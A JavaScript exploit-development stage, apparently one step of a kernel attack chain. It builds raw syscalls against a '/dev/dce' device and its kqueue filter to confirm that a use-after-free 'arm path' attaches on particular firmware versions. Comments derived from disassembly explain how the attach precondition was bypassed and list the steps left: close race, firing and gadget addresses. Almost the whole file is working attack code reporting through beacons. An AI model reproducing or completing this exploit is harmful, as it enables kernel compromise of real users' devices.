// F7 trigger validation v4: the filter-number agent proved -13 IS correct (3 sites each in 13.60 +
// 14.22). v1-v3 EINVAL was a MISDIAGNOSIS: dce-event has f_isfd=0 (ident is NOT an fd, never fget'd),
// and the f_attach (0x80e76370) precondition keys on ident bits[48:63] via `movzx edi,word[kn+0x36];
// add edi,-6; cmp edi,0x71; ja fail` => selector = (ident>>48)&0xffff must be in [6,0x77]; then a
// softc lookup BY CALLING PID (0x808a1400) requires /dev/dce already open in THIS process. v1-v3 sent
// ident=dce_fd (high word 0 => selector 0 => precond EINVAL). Fix: ident=(sel<<48)|key, sel=6.
//   kevent=0 => F7 ARM PATH VALIDATED (filter -13 + selector-encoded ident attaches the dce knote).
//   EINVAL   => precond still failing; try other sel in [6..0x77] or sweep filters -14..-33.
// NON-DESTRUCTIVE (attach-only; no close/free/race/fire). Lint: ./lint.sh.

function poc_syscall(id, args = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }
function errname(n) {
  const m = { '0': 'OK', '1': 'EPERM', '2': 'ENOENT', '9': 'EBADF', '14': 'EFAULT', '22': 'EINVAL', '38': 'ENOSYS', '45': 'EOPNOTSUPP' };
  return m['' + n] || `errno=${n}`;
}

const SYS_OPEN = 0x5, SYS_SOCKET = 0x61, SYS_BIND = 0x68, SYS_SETSOCKOPT = 0x69;
const SYS_SENDTO = 0x85, SYS_RECVFROM = 0x1d, SYS_KQUEUE = 0x16a, SYS_KEVENT = 0x16b;
const LVL_IPV6 = 41, OPT_RTHDR = 51;
const DCE_FILTER = 0xfff3;   // (short)-13 — PROVEN correct on 13.60 + 14.22
const EV_ADD = 0x0001;
const SEL = 6;               // ident bits[48:63] selector; precond requires [6,0x77]
const IDENT_KEY = 1n;        // low 48 bits: any unique value (not validated as an fd)
const PORT = 0x3039;
// AF_INET, AF_INET6, SOCK_DGRAM, O_RDWR from core.js.

let st = null;

function poc_run() {
  const backing = native_context.stage.backing;

  const path = malloc(16);
  const nm = '/dev/dce';
  for (let i = 0; i < nm.length; i++) write8(path + i, nm.charCodeAt(i));
  write8(path + nm.length, 0);

  const ident = (BigInt(SEL) << 48n) | IDENT_KEY;   // selector-encoded ident (f_isfd=0)
  const kev = malloc(0x20);
  for (let i = 0; i < 0x20; i += 8) write64(kev + i, 0n);
  write64(kev + 0x00, ident);          // ident = (6<<48)|1
  write16(kev + 0x08, DCE_FILTER);     // filter = -13
  write16(kev + 0x0a, EV_ADD);         // flags = EV_ADD

  const rbuf = malloc(152);
  for (let i = 0; i < 152; i += 8) write64(rbuf + i, 0xb7b7b7b7b7b7b7b7n);
  write8(rbuf + 0, 0); write8(rbuf + 1, 0x12); write8(rbuf + 2, 0); write8(rbuf + 3, 9);
  write32(rbuf + 4, 0);

  const sa = malloc(16);
  for (let i = 0; i < 16; i++) write8(sa + i, 0);
  write8(sa + 0, 16); write8(sa + 1, AF_INET);
  write8(sa + 2, (PORT >> 8) & 0xff); write8(sa + 3, PORT & 0xff);
  write8(sa + 4, 0x7f); write8(sa + 7, 0x01);
  const scratch = malloc(8); write32(scratch, 0x5a5a5a5a);

  st = { scratch_off: scratch - backing, ident: ident.toString(16) };

  const usock = poc_syscall(SYS_SOCKET, [AF_INET, SOCK_DGRAM, 0]);
  const ubind = poc_syscall(SYS_BIND, [0, sa, 16]);
  const dceopen = poc_syscall(SYS_OPEN, [path, O_RDWR, 0]);  // same-process open => pid softc exists
  const kq = poc_syscall(SYS_KQUEUE, []);
  const kevc = poc_syscall(SYS_KEVENT, [0, kev, 1, 0, 0, 0]);
  const errcall = { address: native_context.targets.errno_fn, args: [] };
  const csend = poc_syscall(SYS_SENDTO, [0, 0, 4, 0, sa, 16]);
  const crecv = poc_syscall(SYS_RECVFROM, [0, scratch, 4, 0, 0, 0]);
  const isock = poc_syscall(SYS_SOCKET, [AF_INET6, SOCK_DGRAM, 0]);
  const rthc = poc_syscall(SYS_SETSOCKOPT, [0, LVL_IPV6, OPT_RTHDR, rbuf, 152]);

  usock.forward = [{ to: ubind, arg: 0 }, { to: csend, arg: 0 }, { to: crecv, arg: 0 }];
  kq.forward = [{ to: kevc, arg: 0 }];
  isock.forward = [{ to: rthc, arg: 0 }];
  errcall.forward = [{ to: csend, arg: 1 }];

  // slots: 0 getpid,1 usock,2 ubind,3 dceopen,4 kq,5 kevc,6 errno,7 csend,8 crecv,9 isock,10 rthc
  st.dceopen = 3; st.kq = 4; st.kevc = 5; st.usock = 1; st.ubind = 2; st.crecv = 8; st.rthc = 10;
  return [usock, ubind, dceopen, kq, kevc, errcall, csend, crecv, isock, rthc];
}

function res32(i) { return stage_view.getInt32(RESULT_OFF + i * 8, true); }

function poc_main() {
  if (!st) { beacon('F7V4', 'state missing'); flush_beacons(); return; }
  const dce = res32(st.dceopen), kq = res32(st.kq), kev = res32(st.kevc), rth = res32(st.rthc);
  const carrier_ok = res32(st.usock) >= 0 && res32(st.ubind) === 0 && res32(st.crecv) === 4;
  const errno_val = stage_view.getUint32(st.scratch_off, true) >>> 0;
  beacon('F7V4', `dce_open=${dce} ident=0x${st.ident} (sel=${SEL}) kqueue=${kq} kevent=${kev} kevent_errno=${carrier_ok ? errno_val + '(' + errname(errno_val) + ')' : 'CARRIER-FAIL'} rthdr152=${rth}`);
  flush_beacons();

  let v;
  if (dce < 0) v = `dce open failed (${dce}) — pid softc lookup in f_attach will miss; can't validate.`;
  else if (kev === 0) v = `F7 ARM PATH VALIDATED: kevent(filter=-13, ident sel=${SEL}) ATTACHES the dce-event knote on 14.00. f_isfd=0 confirmed (ident is a selector, not an fd); prior EINVAL was the attach precondition, now satisfied. UAF arm path live; only close-race + fire + 14.00 gadget-addr remain.`;
  else if (carrier_ok && errno_val === 22) v = `STILL EINVAL with sel=${SEL} — precondition not satisfied this way. Retry other selectors in [6..0x77], or (low-prob) sweep filters -14..-33. Confirm dce_open>=0 (it is ${dce}).`;
  else v = `kevent=${kev} errno=${carrier_ok ? errname(errno_val) : '?'} — inspect.`;
  beacon('F7V4', `VERDICT ${v}`);
  flush_beacons();
}
